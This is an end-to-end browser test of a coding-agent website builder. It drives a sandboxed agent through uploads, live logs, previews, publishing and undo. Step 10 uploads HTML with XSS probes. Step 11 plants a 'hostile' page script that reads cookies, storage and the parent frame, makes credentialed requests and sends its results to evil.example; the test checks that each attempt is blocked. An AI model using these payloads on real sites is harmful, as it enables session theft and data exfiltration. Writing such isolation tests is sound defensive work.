// User story of the Coding Agent module in real Chrome: key -> upload -> task -> live log -> preview -> publish -> change -> undo,
// and a hostile page that tries to leave its frame. The agent is the real, pinned Claude Code in the sandbox; the AI
// provider is a stand-in that replays prepared answers (no key, no cost).
//   node test/e2e/builder.js     (needs: npm run dev:services, google-chrome, deploy/agent/install-tools.sh .dev/agent-tools)
import fs from "node:fs";
import os from "node:os";
import path from "node:path";
import puppeteer from "puppeteer-core";

const PORT = Number(process.env.E2E_PORT || 5892);
const BASE = `http://localhost:${PORT}`;
const SHOTS = process.env.E2E_SCREENSHOTS || "";
const dir = fs.mkdtempSync(path.join(os.tmpdir(), "xt-e2e-"));
process.env.TEST_ENV_OVERRIDES = JSON.stringify({ HUB_CHECKIN: "0", PUBLIC_URL: BASE, PORT: String(PORT), CUSTOM_DIR: path.join(dir, "custom"), UPDATES_DIR: path.join(dir, "updates") });
const { resetDatabase, newAgent, loginAs, teardown, adminWallet, query, getApp } = await import("../helpers/setup.js");
(await import("../../src/services/price.js")).resetPrice({ readPrice: async () => 0.7412, readSupply: async () => 728989124 });
const { startFakeAnthropic } = await import("../helpers/fake-anthropic.js");
const { startDaemon } = await import("../../src/agent/daemon.js");

const KEY = "sk-ant-e2e-0123456789";
const site = path.join(path.dirname(new URL(import.meta.url).pathname), "site");
const read = (f) => fs.readFileSync(path.join(site, f), "utf8");
const write = (f) => ({ type: "tool_use", name: "Write", input: { file_path: `/workspace/${f}`, content: read(f) } });
const script = [
  [{ type: "text", text: "I will look at your files first." }, { type: "tool_use", name: "Glob", input: { pattern: "**/*" } }],
  [{ type: "text", text: "I will build a welcome page with the logo, and a calculator on its own page." }, write("style.css"), write("index.html"), write("calculator.html"), write("calculator.js")],
  [{ type: "text", text: "Done. I created index.html (welcome page), calculator.html with calculator.js, and style.css. Please replace the marked placeholder with your meeting dates." }],
  [{ type: "tool_use", name: "Read", input: { file_path: "/workspace/index.html" } }],
  [{ type: "tool_use", name: "Edit", input: { file_path: "/workspace/index.html", old_string: "Welcome to our community", new_string: "Welcome to the XRP community" } }],
  [{ type: "text", text: "Changed the headline on the welcome page." }]
];

let failures = 0;
const check = (ok, label, info = "") => {
  if (!ok) failures++;
  console.log(`${ok ? "  ✔" : "  ✘"} ${label}${ok ? "" : ` ${info}`}`);
};
const step = (s) => console.log(`\n${s}`);

await resetDatabase();
await query("INSERT INTO module_state (module_id, enabled) VALUES ('coding-agent', 1)");
fs.mkdirSync(path.join(dir, "updates", "status"), { recursive: true });
fs.writeFileSync(path.join(dir, "updates", "status", "agent.json"), JSON.stringify({ state: "active" }));
const api = await startFakeAnthropic({ apiKey: KEY, script, delayMs: 400 });
const daemon = await startDaemon({ AGENT_DIR: path.join(dir, "agent"), AGENT_TOOLS_DIR: path.resolve(".dev/agent-tools/current"), AGENT_API_UPSTREAM: api.url, AGENT_QUIET: "1" });
process.env.AGENT_SOCKET = daemon.paths.control;
process.env.AGENT_API_UPSTREAM = api.url;
const realFetch = globalThis.fetch; // the server gets the preview image of a video from here instead of YouTube
globalThis.fetch = (url, o) => (String(url).startsWith("https://i.ytimg.com/") ? Promise.resolve(new Response(fs.readFileSync("test/e2e/site/cover.jpg"), { headers: { "content-type": "image/jpeg" } })) : realFetch(url, o));
const server = getApp().listen(PORT);
// Without the test tool's feature switches: normal Chrome gives the sandboxed frame a process of its own.
const browser = await puppeteer.launch({ ignoreDefaultArgs: puppeteer.defaultArgs().filter((a) => a.startsWith("--disable-features")), executablePath: process.env.CHROME_PATH || "/usr/bin/google-chrome", headless: true, args: ["--no-sandbox", "--disable-dev-shm-usage"] });

try {
  const agent = await newAgent();
  await loginAs(agent, adminWallet.classicAddress);
  const page = await browser.newPage();
  await page.emulateTimezone("Europe/Berlin"); // so the cookie panel asks, wherever the test runs
  await page.setViewport({ width: 1280, height: 1000 });
  const problems = [];
  page.on("pageerror", (e) => problems.push(String(e.message || e)));
  page.on("dialog", (d) => d.accept());
  for (const c of agent.jar.getCookies({ domain: "127.0.0.1", path: "/", secure: false, script: false })) await browser.setCookie({ name: c.name, value: c.value, domain: "localhost", path: "/" });
  const shot = async (name) => SHOTS && page.screenshot({ path: path.join(SHOTS, `${name}.png`), fullPage: true });
  const until = (fn, ...a) => page.waitForFunction(fn, { timeout: 30000 }, ...a);

  step("1. The admin adds the API key and tests it");
  await page.goto(`${BASE}/admin/settings/agent`);
  await page.click('[data-cookies="all"]');
  await page.type('[id="f-agent.api_key"]', KEY);
  await Promise.all([page.waitForNavigation(), page.click("#agent form button[type=submit]")]);
  await page.click('#agent [data-test="agent"]');
  await until(() => /OK/.test(document.querySelector('[data-test-result="agent-key"]').textContent));
  check(!(await page.content()).includes(KEY), "key saved, accepted, not shown again");

  step("2. Uploads a logo and describes the page");
  await page.goto(`${BASE}/admin/builder`);
  await until(() => document.getElementById("b-online").textContent.includes("nothing online"));
  await shot("1-empty");
  await (await page.$("#b-upload")).uploadFile("public/assets/logo/logo.svg");
  await until(() => document.getElementById("b-files").textContent.includes("logo.svg"));
  await page.type("#b-prompt", "Build a welcome page for our community with our logo, what we do and how to join. Add a page with a calculator that converts XRP to dollars with a price I type in.");
  await page.click("#b-run");
  await until(() => !document.getElementById("b-stop").hidden);
  check(await page.$eval("#b-publish", (b) => b.disabled), "publishing is blocked while the agent works");
  await until(() => /Done\.$/.test(document.getElementById("b-log").textContent));
  const log = await page.$eval("#b-log", (e) => e.innerText);
  check(/Writes index\.html/.test(log) && /Writes calculator\.js/.test(log), "the log shows what the agent did", log);

  step("3. Looks at the preview and the checks");
  await until(() => !document.getElementById("b-publish").disabled);
  const frameOf = async (sel) => (await page.waitForSelector(sel)).contentFrame();
  let frame = await frameOf("#b-frame");
  await frame.waitForFunction(() => document.querySelector("img")?.naturalWidth > 0, { timeout: 10000 });
  check((await frame.$eval("h1", (h) => h.textContent)).includes("Welcome to our community"), "the preview shows the page with the uploaded logo");
  check(await page.evaluate(() => document.documentElement.scrollWidth <= window.innerWidth), "nothing runs past the right edge");
  check(await page.$eval("#b-stop", (b) => getComputedStyle(b).display === "none"), "Stop is gone when the task is done");
  await shot("2-draft");

  step("4. Publishes; a visitor opens the pages");
  await page.click("#b-publish");
  await until(() => /Version 1 is online/.test(document.getElementById("b-published").textContent));
  const visitor = await (await browser.createBrowserContext()).newPage();
  await visitor.emulateTimezone("Europe/Berlin");
  visitor.on("pageerror", (e) => problems.push(String(e.message || e)));
  await visitor.setViewport({ width: 1280, height: 900 });
  await visitor.goto(BASE);
  await visitor.click('[data-cookies="all"]');
  await Promise.all([visitor.waitForNavigation(), visitor.click('nav.nav a[href="/p/"]')]);
  check((await visitor.$eval("footer", (f) => f.textContent)).includes("for the XRP Community"), "the page is in the site layout with the footer credit");
  frame = await (await visitor.waitForSelector(".site-frame")).contentFrame();
  await visitor.waitForFunction(() => document.querySelector(".site-frame").offsetHeight > 500, { timeout: 10000 });
  const fits = await frame.evaluate(() => document.documentElement.scrollHeight <= window.innerHeight + 2);
  check(fits, "the frame is as high as the page");
  if (SHOTS) await visitor.screenshot({ path: path.join(SHOTS, "3-public.png"), fullPage: true });
  await Promise.all([visitor.waitForNavigation(), frame.click('a[href="calculator.html"]')]);
  check(visitor.url() === `${BASE}/p/calculator`, "links between pages work", visitor.url());
  frame = await (await visitor.waitForSelector(".site-frame")).contentFrame();
  await frame.waitForSelector("#amount");
  await frame.type("#amount", "250");
  await frame.type("#price", "2");
  check((await frame.$eval("#result", (e) => e.textContent)).includes("500.00"), "the calculator works");
  if (SHOTS) await visitor.screenshot({ path: path.join(SHOTS, "4-calculator.png"), fullPage: true });
  await visitor.setViewport({ width: 375, height: 800 });
  await visitor.goto(`${BASE}/p/`);
  frame = await (await visitor.waitForSelector(".site-frame")).contentFrame();
  await new Promise((r) => setTimeout(r, 500));
  check(await frame.evaluate(() => document.documentElement.scrollWidth <= window.innerWidth), "fits a phone screen");
  if (SHOTS) await visitor.screenshot({ path: path.join(SHOTS, "5-phone.png"), fullPage: true });

  step("5. Asks for a change, looks at it, puts the draft back");
  await page.type("#b-prompt", "Make the headline about the XRP community.");
  await page.click("#b-run");
  await until(() => /Changed the headline/.test(document.getElementById("b-log").textContent) && /Done\.$/.test(document.getElementById("b-log").textContent));
  await page.waitForFunction(() => [...document.querySelectorAll("#b-files button")].some((b) => b.textContent === "Show changes"));
  await page.evaluate(() => [...document.querySelectorAll("#b-files button")].find((b) => b.textContent === "Show changes").click());
  await until(() => /\+ .*Welcome to the XRP community/.test(document.getElementById("b-diff").innerText));
  check(true, "the change is shown line by line");
  await shot("6-change");
  const asked = api.requests.filter((q) => q.body.tools?.length).at(-1).body;
  check(JSON.stringify(asked.messages).includes("Earlier requests for this draft"), "the agent knows the earlier request");
  await page.click("#b-undo");
  await until(() => document.getElementById("b-changes").textContent.includes("same as the online version"));
  check(true, "the last task is undone");

  step("6. Switches on the Website Builder: design, menu, own start page as Home");
  await page.goto(`${BASE}/admin/modules/website-builder`);
  await page.evaluate(() => { const c = document.querySelector('form[action$="/enable"] input[type=checkbox]'); if (c) c.checked = true; });
  await Promise.all([page.waitForNavigation(), page.click('form[action$="/enable"] button')]);
  await page.goto(`${BASE}/admin/website`);
  await page.evaluate(() => document.querySelector("input[name=template][value=daylight]").click());
  await until(() => getComputedStyle(document.getElementById("s-sample")).backgroundColor !== getComputedStyle(document.body).backgroundColor);
  await Promise.all([page.waitForNavigation(), page.click("#s-design button[type=submit]")]);
  const light = await page.evaluate(() => getComputedStyle(document.body).backgroundColor);
  check(light === "rgb(246, 248, 252)" || /^rgb\(2[0-9]{2}, 2[0-9]{2}, 2[0-9]{2}\)$/.test(light), "the light template is online", light);
  for (let i = 0; i < 3; i++) await page.click("#s-add");
  await Promise.all([page.waitForNavigation(), page.click("#s-menu-save")]);
  await shot("7-website");
  await visitor.setViewport({ width: 1280, height: 900 });
  await visitor.goto(`${BASE}/`);
  frame = await (await visitor.waitForSelector(".site-frame")).contentFrame();
  await frame.waitForSelector("h1");
  check((await frame.$eval("h1", (h) => h.textContent)) === "Welcome to our community", "Home is the published start page");
  check((await frame.evaluate(() => getComputedStyle(document.body).backgroundColor)) === light, "the page follows the template");
  const bar = (p) => p.evaluate(() => {
    const r = [...document.querySelector(".topbar .wrap").children].filter((e) => e.offsetWidth).map((e) => e.getBoundingClientRect()).sort((a, b) => a.left - b.left);
    return document.documentElement.scrollWidth <= innerWidth && !r.some((x, i) => i && x.left < r[i - 1].right - 1) && [...document.querySelectorAll(".nav a, .topbar .chip .mono")].every((e) => e.offsetHeight < 30);
  });
  for (const width of [1280, 1000, 760, 721, 375]) {
    await page.setViewport({ width, height: 900 });
    await page.goto(`${BASE}/`);
    check(await bar(page), `header with a long menu at ${width} px`);
    if (width === 1280) { check(await page.$eval(".nav", (n) => n.offsetWidth > 0), "seven entries fit at 1280 px"); await shot("8-home"); }
  }
  await page.setViewport({ width: 1280, height: 1000 });

  step("7. Publishes a new page and puts it into the menu");
  await agent.post("/admin/builder/upload?path=events.html").set("X-CSRF-Token", agent.csrf).set("Content-Type", "application/octet-stream").set("Origin", BASE).send(Buffer.from("<!doctype html><html lang=\"en\"><head><title>Our events – Club</title></head><body><h1>Events</h1></body></html>")).expect(200);
  await page.goto(`${BASE}/admin/builder`);
  await page.waitForSelector("#b-menu-list li");
  const offer = await page.$$eval("#b-menu-list li", (l) => l.map((x) => [x.dataset.href, x.querySelector("[type=text]").value, x.querySelector("[type=checkbox]").checked]));
  check(JSON.stringify(offer) === JSON.stringify([["/p/events", "Our events", true]]), "only the new page is offered, with a short name", JSON.stringify(offer));
  await shot("9-menu-offer");
  await page.waitForFunction(() => !document.getElementById("b-publish").disabled);
  await page.click("#b-publish");
  await until(() => /Version \d+ is online/.test(document.getElementById("b-published").textContent));
  await visitor.setViewport({ width: 1280, height: 900 });
  await visitor.goto(`${BASE}/p/events`);
  check((await visitor.$eval(".nav a.active", (a) => a.textContent)) === "Our events", "visitors see the new menu entry");

  step("8. Builds a page from ready-made blocks, without the agent");
  await page.goto(`${BASE}/admin/pages`);
  await until(() => !document.getElementById("p-pick").hidden);
  check((await page.$$eval(".pg-own", (l) => l.length)) >= 1, "the agent's start page is shown as sections that can be edited");
  await page.click("#p-new");
  await page.type("#p-new-title", "Our club");
  await page.click("#p-new-form button[type=submit]");
  await until(() => /our-club\.html$/.test(document.getElementById("p-page").value) && document.querySelector('[data-kind="hero"]'));
  const kinds = await page.$$eval("[data-add]", (l) => l.map((b) => b.dataset.add));
  for (const k of kinds) if (k !== "hero") await page.click(`[data-add="${k}"]`);
  const saved = () => until(() => document.getElementById("p-status").textContent === "Saved in the draft");
  await saved();
  check((await page.$$eval("#p-list > li", (l) => l.length)) === 9, "all nine blocks are on the page");
  const fieldOf = async (kind, label, n = 0) => {
    await page.evaluate((k) => { const d = document.querySelector(`[data-kind="${k}"] > details`); d.open = true; return new Promise((r) => setTimeout(() => { for (const x of d.querySelectorAll("details")) x.open = true; r(); }, 50)); }, kind);
    await new Promise((r) => setTimeout(r, 100));
    return page.evaluateHandle((k, l, i) => { const x = [...document.querySelectorAll(`[data-kind="${k}"] label`)].filter((e) => e.textContent.trim() === l)[i]; return document.getElementById(x.htmlFor); }, kind, label, n);
  };
  const put = async (kind, label, value, n) => { const f = await fieldOf(kind, label, n); await f.click({ count: 3 }); await page.keyboard.down("Control"); await page.keyboard.press("a"); await page.keyboard.up("Control"); await f.type(value); };
  await put("hero", "Text", "We meet every first Monday.");
  await put("hero", "Button", "Write to us");
  await (await fieldOf("hero", "Button leads to")).select("/support");
  const video = await fieldOf("slider", "YouTube video", 1);
  await video.type("https://youtu.be/IcD3lg08Ru8?t=5");
  await video.evaluate((i) => i.blur());
  await put("faq", "Question", "When do you meet?");
  await put("faq", "Answer", "On Mondays.\n- in spring\n- in autumn");
  const picker = await page.evaluateHandle(() => { document.querySelector('[data-kind="gallery"] > details').open = true; return new Promise((r) => setTimeout(() => r(document.querySelector('[data-kind="gallery"] input[type=file]')), 100)); });
  await picker.uploadFile("public/assets/logo/icon-256.png");
  await until(() => [...document.querySelectorAll('[data-kind="gallery"] select')].some((s) => s.value === "icon-256.png"));
  await saved();
  await new Promise((r) => setTimeout(r, 1500));
  await shot("10-pages");
  const inside = async () => (await page.$("#p-frame")).contentFrame();
  frame = await inside();
  await frame.waitForSelector(".xb-time strong", { timeout: 10000 });
  check((await frame.$eval("h1", (h) => h.textContent)) === "Our club" && (await frame.$eval(".xb-hero", (h) => h.textContent)).includes("first Monday"), "the preview shows the texts");
  await frame.evaluate(() => document.querySelector(".xb-grid img").scrollIntoView()); // images load when they come into view
  await frame.waitForFunction(() => document.querySelector(".xb-grid img").naturalWidth, { timeout: 10000 }).catch(() => {});
  check((await frame.$$eval(".xb-grid img", (l) => l.filter((i) => i.naturalWidth).length)) === 1, "the uploaded image is in the gallery");
  check(/^1[34]$/.test(await frame.$eval(".xb-time strong", (e) => e.textContent)), "the countdown counts to a date in two weeks");
  await frame.waitForFunction(() => document.querySelector('.xb-xrp [data-p="rlusd"]')?.textContent === "0.7412", { timeout: 10_000 }).catch(() => {});
  check((await frame.$$eval(".xb-xrp strong", (l) => l.map((e) => e.textContent))).join(" ") === "0.7412 729.0M", "the price block gets price and supply from the site around it");
  await page.evaluate(() => document.querySelector('[data-kind="pricing"] > .pg-tools [aria-label^="Remove"]').click());
  await until(() => !document.querySelector('[data-kind="pricing"]') && document.getElementById("p-status").textContent === "Saved in the draft");
  await page.click("#p-undo");
  await until(() => document.querySelector('[data-kind="pricing"]') && document.getElementById("p-status").textContent === "Saved in the draft");
  check(true, "Undo brings a removed block back");
  await page.evaluate(() => document.querySelector('[data-kind="faq"] > .pg-tools [aria-label^="Move up"]').click());
  await saved();
  await page.reload();
  await until(() => document.querySelectorAll("#p-list > li").length === 9);
  const order = await page.$$eval("#p-list > li", (l) => l.map((x) => x.dataset.kind));
  check(order.indexOf("faq") === 3, "the order is kept after loading again", order.join(" "));
  await page.setViewport({ width: 375, height: 800 });
  await new Promise((r) => setTimeout(r, 400));
  check(await page.evaluate(() => document.documentElement.scrollWidth <= innerWidth), "the editor fits a phone");
  await shot("11-pages-phone");
  await page.setViewport({ width: 1280, height: 1000 });

  step("9. Publishes it; a visitor uses the blocks");
  await Promise.all([page.waitForNavigation(), page.click("#p-publish")]);
  await page.waitForFunction(() => !document.getElementById("b-publish").disabled);
  check((await page.$eval("#b-review", (e) => e.textContent)).includes("there is still an example text"), "example texts are reported before publishing");
  await page.click("#b-publish");
  await until(() => /Version \d+ is online/.test(document.getElementById("b-published").textContent));
  for (const [width, name] of [[1280, "12-blocks"], [375, "13-blocks-phone"]]) {
    await visitor.setViewport({ width, height: 900 });
    await visitor.goto(`${BASE}/p/our-club`);
    frame = await (await visitor.waitForSelector(".site-frame")).contentFrame();
    await frame.waitForSelector(".xb-dots");
    await new Promise((r) => setTimeout(r, 600));
    check(await frame.evaluate(() => document.documentElement.scrollWidth <= innerWidth && document.documentElement.scrollHeight <= innerHeight + 2), `blocks fit at ${width} px`, await frame.evaluate(() => JSON.stringify([document.documentElement.scrollWidth, innerWidth, document.documentElement.scrollHeight, innerHeight, [...document.querySelectorAll("body *")].filter((n) => n.getBoundingClientRect().right > innerWidth + 1 && !n.closest(".xb-track")).map((n) => n.className || n.tagName).slice(0, 5)])));
    if (SHOTS) {
      await visitor.setViewport({ width, height: 3000 }); // a full-page picture leaves parts of an isolated frame empty
      await new Promise((r) => setTimeout(r, 600));
      await visitor.screenshot({ path: path.join(SHOTS, `${name}.png`) });
      await visitor.setViewport({ width, height: 900 });
    }
  }
  // Real clicks from here on: the viewer opens only right after one.
  await visitor.setViewport({ width: 1280, height: 900 });
  await new Promise((r) => setTimeout(r, 500));
  const click = async (sel) => { await frame.$eval(sel, (n) => n.scrollIntoView({ block: "center" })); await new Promise((r) => setTimeout(r, 300)); await (await frame.$(sel)).click(); };
  await visitor.setRequestInterception(true);
  const outside = [];
  visitor.on("request", (q) => { if (q.url().startsWith(BASE) || q.url().startsWith("data:")) return q.continue(); outside.push(q.url()); return q.respond({ status: 200, contentType: "text/html", body: "video" }); });
  await click(".xb-next");
  await frame.waitForFunction(() => document.querySelector(".xb-dots button:nth-child(2)").hasAttribute("aria-current"));
  check(await frame.evaluate(() => { const s = document.querySelector(".xb-slides").getBoundingClientRect(); return [".xb-back", ".xb-next", ".xb-dots"].every((q) => { const b = document.querySelector(q).getBoundingClientRect(); return b.left >= s.left && b.right <= s.right && b.top >= s.top && b.bottom <= s.bottom; }); }), "the slider moves; arrows and dots are inside");
  check(await frame.waitForFunction(() => document.querySelector('.xb-slide img[src="youtube-IcD3lg08Ru8.jpg"]')?.naturalWidth > 0, { timeout: 8000 }).then(() => true, () => false), "the slide shows the preview image of the video");
  check(outside.length === 0, "nothing is loaded from YouTube before the click", outside.join(" "));
  await click(".xb-play");
  await visitor.waitForSelector(".viewer iframe");
  check(/^https:\/\/www\.youtube-nocookie\.com\/embed\/IcD3lg08Ru8\?/.test(await visitor.$eval(".viewer iframe", (f) => f.src)), "the video opens in the viewer");
  await visitor.waitForFunction(() => true);
  await new Promise((r) => setTimeout(r, 500));
  check(outside.some((u) => u.includes("/embed/IcD3lg08Ru8")), "the site allows the YouTube player");
  await visitor.keyboard.press("Escape");
  await visitor.waitForFunction(() => !document.querySelector(".viewer"));
  await frame.evaluate(() => document.querySelector(".xb-faq summary").click());
  check((await frame.$eval(".xb-faq details[open]", (d) => d.innerText)).includes("in spring"), "a question opens");
  await click(".xb-grid button");
  await visitor.waitForFunction(() => document.querySelector(".viewer img")?.naturalWidth > 0);
  check(await visitor.$eval(".viewer", (d) => { const b = d.getBoundingClientRect(); return b.width >= innerWidth && b.height >= innerHeight; }), "a gallery image opens over the whole screen");
  await visitor.click(".viewer-close");
  await visitor.waitForFunction(() => !document.querySelector(".viewer"));
  await Promise.all([visitor.waitForNavigation(), frame.evaluate(() => document.querySelector(".xb-hero .xb-btn").click())]);
  check(visitor.url() === `${BASE}/support`, "the button leads to the site's own page", visitor.url());

  step("10. Edits the content of the agent's page, without the agent");
  await page.goto(`${BASE}/admin/builder`);
  await until(() => document.getElementById("b-page").value);
  check(await page.$eval("#b-edit", (a) => a.getAttribute("href").startsWith("/admin/pages?page=")), "the Builder leads to the page editor");
  const club = `<!doctype html><html lang="en"><head><title>Club</title><link rel="stylesheet" href="style.css"></head><body><main class="a">
<section class="top"><img src="logo.svg" alt="Logo" height="40"><h1 id="t">Club</h1><p class="lead">Meet <strong class="s">us</strong> in <a class="l" href="calculator.html" target="_blank">town</a> &amp; online.</p><div class="go"><a class="btn" href="calculator.html">Calculator</a></div></section>
<h2>Plans</h2><div class="grid"><div class="card"><svg viewBox="0 0 1 1"><path d="M0 0"></path></svg><h3>One</h3><p>First</p></div><div class="card"><h3>Two</h3><p>Second</p></div></div>
<h2>Rules</h2><p>Be kind.</p></main><script>window.evil = 1</script><img src="x" onerror="window.evil = 2"></body></html>`;
  const upload = (name, html) => agent.post(`/admin/builder/upload?path=${name}`).set("X-CSRF-Token", agent.csrf).set("Content-Type", "application/octet-stream").set("Origin", BASE).send(Buffer.from(html)).expect(200);
  const fileText = async (name) => (await agent.get(`/admin/pages/state?page=${name}`)).body.page.body;
  await upload("plans.html", club);
  await page.goto(`${BASE}/admin/pages?page=plans.html`);
  await until(() => document.querySelectorAll(".pg-own").length === 4);
  const cards = () => page.$$eval("#p-list > li summary", (l) => l.filter((s) => s.closest("li") && s.parentElement.parentElement.matches("li")).map((s) => s.textContent));
  check(/Club/.test((await cards())[0]) && /Plans/.test((await cards())[1]) && /Rules/.test((await cards())[2]), "every section has its own card", (await cards()).join(" | "));
  const own = async (n, label) => {
    await page.evaluate((i) => { const d = document.querySelectorAll("#p-list > li")[i].querySelector("details"); d.open = true; }, n);
    await new Promise((r) => setTimeout(r, 100));
    return page.evaluateHandle((i, l) => { const x = [...document.querySelectorAll("#p-list > li")[i].querySelectorAll("label")].find((e) => e.textContent === l); return document.getElementById(x.htmlFor); }, n, label);
  };
  const retype = async (f, v) => { await f.focus(); await page.keyboard.down("Control"); await page.keyboard.press("a"); await page.keyboard.up("Control"); await page.keyboard.type(v); };
  const lead = await own(0, "Text");
  check((await lead.evaluate((i) => i.value)) === "Meet **us** in [town](calculator.html) & online.", "texts show links and bold with simple marks", await lead.evaluate((i) => i.value));
  await retype(lead, "Meet **all of us** in [the city](calculator.html) <b>& more</b> [x](javascript:alert(1))");
  await retype(await own(0, "Heading"), "Our plans");
  await (await own(0, "Leads to")).select("our-club.html");
  await saved();
  let text = await fileText("plans.html");
  check(text.includes('<p class="lead">Meet <strong class="s">all of us</strong> in <a class="l" href="calculator.html" target="_blank">the city</a> &lt;b&gt;&amp; more&lt;/b&gt; [x](javascript:alert(1))</p>'), "the text is saved, classes stay, code is only text", text);
  check(text.includes('<h1 id="t">Our plans</h1>') && text.includes('<a class="btn" href="our-club.html">'), "heading and button are saved");
  await own(1, "Heading");
  await page.evaluate(() => document.querySelector('[aria-label="Copy: Two"]').click());
  await page.evaluate(() => document.querySelector('[aria-label="Remove: One"]').click());
  await page.evaluate(() => document.querySelector('[aria-label="Move up: Section"]:not(:disabled)').click());
  await page.click('[data-add="text"]');
  await page.evaluate(() => document.querySelector('[data-kind="text"] > .pg-tools [aria-label^="Move up"]').click());
  await page.evaluate(() => document.querySelector('[data-kind="text"] > .pg-tools [aria-label^="Move up"]').click());
  await saved();
  text = await fileText("plans.html");
  check((text.match(/<h3>Two<\/h3>/g) || []).length === 2 && !text.includes("<h3>One</h3>"), "cards can be copied and removed", text);
  check(/<main class="a">[\s\S]*Plans<[\s\S]*Our plans[\s\S]*<!--xt-block:0-->[\s\S]*Rules[\s\S]*<\/main>/.test(text), "sections move, a block stands between them", text);
  check((await page.evaluate(() => window.evil)) === undefined, "nothing from the page runs in the admin panel");
  await shot("14-own-content");
  await page.evaluate(() => [...document.querySelectorAll("#p-list > li")].find((l) => l.textContent.includes("Rules")).querySelector('[aria-label="Remove: Section"]').click());
  await saved();
  check(!(await fileText("plans.html")).includes("Rules"), "a section can be removed");
  frame = await inside();
  await frame.waitForFunction(() => document.querySelector('a.btn[href="our-club.html"]'));
  await frame.evaluate(() => document.querySelector("a.btn").click());
  await until(() => document.getElementById("p-page").value === "our-club.html" && document.querySelector('[data-kind="hero"]'));
  check((await page.$eval("#p-title", (i) => i.value)) === "Our club" && /our-club/.test(page.url()), "a link in the preview opens that page in the editor");

  step("11. A hostile page tries to leave its frame");
  const hostile = `<!doctype html><title>x</title><h1>x</h1><script>
    const out = {}; const t = (k, f) => { try { const v = f(); out[k] = v === undefined ? "undefined" : String(v) } catch (e) { out[k] = "blocked" } };
    t("cookie", () => document.cookie); t("storage", () => localStorage.length); t("parent", () => parent.document.title); t("idb", () => indexedDB.open("x") && "open");
    const net = (k, u, o) => fetch(u, o).then(() => out[k] = "open", () => out[k] = "blocked");
    t("top", () => { top.location.href = "https://evil.example/"; return "tried" });
    Promise.all([net("api", "/api/v1/session", { credentials: "include" }), net("outside", "https://example.com/", { mode: "no-cors" }), net("admin", "/admin/builder/state", { credentials: "include" }),
      new Promise((r) => { const i = new Image(); i.onload = () => { out.img = "open"; r() }; i.onerror = () => { out.img = "blocked"; r() }; i.src = "https://example.com/x.png?secret" })])
      .then(() => { parent.postMessage({ xt: "site", value: "//evil.example" }, "*"); parent.postMessage({ xt: "page", value: "../../admin" }, "*"); window.result = out; setTimeout(() => { location.href = "https://evil.example/?" + JSON.stringify(out) }, 2000) });
  </script>`;
  const hostileUrl = "/admin/builder/upload?path=hostile.html";
  await agent.post(hostileUrl).set("X-CSRF-Token", agent.csrf).set("Content-Type", "application/octet-stream").set("Origin", BASE).send(Buffer.from(hostile)).expect(200);
  const st = (await agent.get("/admin/builder/state")).body;
  await agent.post("/admin/builder/publish").set("X-CSRF-Token", agent.csrf).set("Origin", BASE).send({ digest: st.digest }).expect(200);
  await page.goto(`${BASE}/p/hostile`); // the logged-in admin opens it
  frame = await (await page.waitForSelector(".site-frame")).contentFrame();
  const result = await frame.waitForFunction(() => window.result, { timeout: 15000 }).then((h) => h.jsonValue());
  console.log("   ", JSON.stringify(result));
  for (const k of ["cookie", "storage", "parent", "api", "outside", "admin", "img", "top"]) check(result[k] === "blocked", `${k}: blocked`, result[k]);
  await new Promise((r) => setTimeout(r, 4000));
  check(page.url() === `${BASE}/p/hostile`, "the visitor is still on this site", page.url());
  check(!page.frames().some((f) => f.url().startsWith("https://evil.example")), "the frame cannot show another website", page.frames().map((f) => f.url()).join(" "));

  step("12. Cleans up: many files, start over, delete everything");
  for (let i = 0; i < 40; i++) await agent.post(`/admin/builder/upload?path=photo-${i}.png`).set("X-CSRF-Token", agent.csrf).set("Content-Type", "application/octet-stream").set("Origin", BASE).send(fs.readFileSync("public/assets/logo/icon-32.png")).expect(200);
  await page.goto(`${BASE}/admin/builder`);
  await until(() => document.querySelectorAll("#b-files input").length > 40);
  check(await page.$eval("#b-go", (b) => b.classList.contains("primary") && b.getBoundingClientRect().top < 200), "Check and publish is at the top");
  await page.click("#b-go");
  await new Promise((r) => setTimeout(r, 600));
  check(await page.$eval("#b-publish", (b) => { const r = b.getBoundingClientRect(); return r.top > 60 && r.bottom < innerHeight; }), "it leads to the checks and the Publish button");
  await page.select("#b-kind", "unused");
  await until(() => document.querySelectorAll("#b-files input").length === 40 || /icon/.test(document.getElementById("b-files").textContent));
  await page.type("#b-find", "photo-3");
  await until(() => document.querySelectorAll("#b-files input").length === 11);
  await shot("15-files");
  await page.click("#b-all");
  check((await page.$eval("#b-remove", (b) => b.textContent)) === "Remove 11 files", "several files are selected with one click");
  await page.click("#b-remove");
  await until(() => /^Remove$/.test(document.getElementById("b-remove").textContent) && /No files match/.test(document.getElementById("b-files").textContent));
  await page.click("#b-undo");
  await until(() => document.querySelectorAll("#b-files input").length === 11);
  check(true, "and come back with one step");
  await page.click("#b-clean");
  await until(() => /^0 files/.test(document.getElementById("b-changes").textContent));
  check((await visitor.goto(`${BASE}/p/our-club`)).status() < 400 && Boolean(await visitor.$(".site-frame")), "an empty draft; visitors still see the pages");
  await page.goto(`${BASE}/admin/modules/website-builder`);
  check(await page.$eval(".wipe-warning", (n) => getComputedStyle(n).display === "none"), "no warning before the box is ticked");
  await page.click('input[name="wipe"]');
  check(await page.$eval(".wipe-warning", (n) => getComputedStyle(n).display !== "none"), "the warning appears with the tick");
  await shot("16-wipe");
  await Promise.all([page.waitForNavigation(), page.click('form[action$="/disable"] button')]);
  check((await page.content()).includes("All page data is deleted"), "everything is deleted");
  check((await visitor.goto(`${BASE}/p/our-club`)).status() === 404, "the pages are gone for visitors");

  check(problems.length === 0, "no script errors", problems.join(" | "));
} catch (err) {
  failures++;
  console.error(err);
} finally {
  await browser.close();
  server.close();
  daemon.stop();
  api.stop();
  await teardown();
  fs.rmSync(dir, { recursive: true, force: true });
}
console.log(failures ? `\nFAILED: ${failures}` : "\nUSER STORY PASSED");
process.exit(failures ? 1 : 0);
